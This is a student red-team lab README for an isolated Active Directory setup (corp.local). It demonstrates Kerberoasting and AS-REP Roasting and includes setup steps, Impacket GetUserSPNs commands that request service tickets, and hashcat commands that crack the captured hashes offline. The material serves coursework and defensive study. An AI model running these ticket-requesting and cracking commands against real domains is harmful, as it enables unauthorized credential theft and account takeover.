# Active Directory Misconfiguration Lab — Kerberoasting & AS-REP Roasting

Red Team project for **CY376: Network Monitoring, Security and Auditing**.

Exploits two Active Directory misconfigurations in an isolated lab: **Kerberoasting** (MITRE ATT&CK T1558.003) and **AS-REP Roasting** (T1558.004). Both attacks were performed end to end from a standard, unprivileged domain account, and the captured Kerberos tickets were cracked offline with hashcat.

**Author:NUGBLEY MICHAEL
**Index Number:FCM.41.018.190.23

## Lab Summary

| Component | Detail |
|---|---|
| Domain Controller | Windows Server 2022 Standard Evaluation (`CorpDC`, `corp.local`) |
| Networking | VMware Host-Only (VMnet1), `192.168.205.0/24`, fully isolated |
| DC IP | `192.168.205.10` |
| Attacker host | Windows, Python 3.14 + Impacket 0.13.1 (venv), hashcat 7.1.2 |
| Target 1 | `svc_sql` — SPN `MSSQLSvc/sql01.corp.local:1433`, weak password |
| Target 2 | `user_donna` — Kerberos pre-authentication disabled |

## Results (summary)

| Technique | Target | Captured hash type |
|---|---|---|
| Kerberoasting (T1558.003) | `svc_sql` (SPN `MSSQLSvc/sql01.corp.local:1433`) | `$krb5tgs$23$` — cracked offline with hashcat `-m 13100` |
| AS-REP Roasting (T1558.004) | `user_donna` (pre-authentication disabled) | `$krb5asrep$23$` — cracked offline with hashcat `-m 18200` |

> Recovered plaintext passwords are documented in the report (`docs/`) and are simulated lab data.
> No credentials are committed to this repository.


## How to Run (summary)

1. **Build the DC:** create a Windows Server 2022 VM on VMware Workstation with a Host-Only (VMnet1) adapter, static IP `192.168.205.10`.
2. **Promote to domain controller:** `Install-WindowsFeature AD-Domain-Services` then `Install-ADDSForest -DomainName "corp.local"`.
3. **Seed the vulnerable accounts:** run `configs/seed_ad_accounts.ps1` on the DC.
   Credentials are read from the environment — copy `configs/lab.config.ps1.example` to
   `configs/lab.config.ps1`, fill it in, and dot-source it first. The real config file is
   gitignored.
4. **Install attacker tooling:**
   ```powershell
   python -m venv C:\openlab\venv
   C:\openlab\venv\Scripts\python.exe -m pip install impacket
   
Attack — Kerberoasting:
   python GetUserSPNs.py -dc-ip 192.168.205.10 corp.local/user_bob:$PASS
python GetUserSPNs.py -dc-ip 192.168.205.10 -request corp.local/user_bob:$PASS -outputfile kerb.txt

Crack offline
   hashcat.exe -m 13100 kerb.txt rockyou.txt
hashcat.exe -m 18200 asrep.txt rockyou.txt
